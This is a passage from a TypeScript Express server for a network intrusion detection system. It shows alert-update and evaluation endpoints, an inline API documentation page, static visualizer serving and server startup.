      analyst_status && validStatuses.includes(analyst_status)
        ? analyst_status
        : String(row.analyst_status || 'open');
    const nextNotes =
      analyst_notes !== undefined
        ? analyst_notes
        : row.analyst_notes !== null && row.analyst_notes !== undefined
          ? String(row.analyst_notes)
          : null;

    db.prepare(`UPDATE alerts SET analyst_status = ?, analyst_notes = ? WHERE id = ?`).run(
      nextStatus,
      nextNotes,
      req.params.id,
    );
    const updatedRow = db.prepare(`SELECT * FROM alerts WHERE id = ?`).get(req.params.id) as Record<string, unknown>;
    res.json(rowToAlert(updatedRow));
  });

  // 9. GET /api/evaluation
  app.get('/api/evaluation', (_req, res) => {
    if (!fs.existsSync(EVAL_PATH)) {
      res.status(404).json({ detail: 'No evaluation found. Run the training script first.' });
      return;
    }
    const evalData = JSON.parse(fs.readFileSync(EVAL_PATH, 'utf-8'));
    res.json(evalData);
  });

  // OpenAPI JSON spec at /docs/openapi.json & interactive HTML overview at /docs
  app.get('/docs', (_req, res) => {
    res.setHeader('Content-Type', 'text/html; charset=utf-8');
    res.send(`<!doctype html>
<html>
<head><title>Hybrid IDS - OpenAPI Documentation</title>
<style>body{font-family:system-ui,sans-serif;max-width:920px;margin:2rem auto;padding:0 1rem;color:#0f172a;background:#f8fafc}code{background:#e2e8f0;padding:2px 6px;border-radius:4px}.ep{background:#fff;border:1px solid #e2e8f0;border-radius:8px;padding:12px 16px;margin-bottom:10px}</style>
</head>
<body>
<h1>Hybrid Network Intrusion Detection System — REST API (/api)</h1>
<p>Authoritative contract endpoints active on this server:</p>
<div class="ep"><strong>GET</strong> <code>/api/health</code> — Engine status (Suricata, ML Model, SQLite Database)</div>
<div class="ep"><strong>POST</strong> <code>/api/jobs</code> — Multipart PCAP/PCAPNG upload (max 100 MB)</div>
<div class="ep"><strong>GET</strong> <code>/api/jobs</code> — List all analysis jobs</div>
<div class="ep"><strong>GET</strong> <code>/api/jobs/{id}</code> — Job progress, engine_status, flow & alert counts</div>
<div class="ep"><strong>GET</strong> <code>/api/jobs/{id}/export?format=csv|json</code> — Download job alerts</div>
<div class="ep"><strong>GET</strong> <code>/api/summary?job_id=optional</code> — Aggregated dashboard metrics & timeline</div>
<div class="ep"><strong>GET</strong> <code>/api/alerts?job_id=&category=&method=&search=&page=1&page_size=20</code> — Paginated alerts sorted by risk_score desc</div>
<div class="ep"><strong>GET</strong> <code>/api/alerts/{id}</code> — Full alert detail & 4-component risk breakdown</div>
<div class="ep"><strong>GET</strong> <code>/api/evaluation</code> — Held-out CICIDS2017 evaluation metrics & confusion matrix</div>
</body></html>`);
  });

  const visualizerPath = path.join(process.cwd(), 'visualizer');
  app.use('/visualizer', express.static(visualizerPath));
  app.get('/visualizer', (_req, res) => {
    res.sendFile(path.join(visualizerPath, 'ips_firewall_visualizer.html'));
  });

  if (process.env.NODE_ENV !== 'production') {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), 'dist');
    app.use(express.static(distPath));
    app.get('*', (_req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`Hybrid IDS Server listening on http://localhost:${PORT}`);
  });
}

startServer();
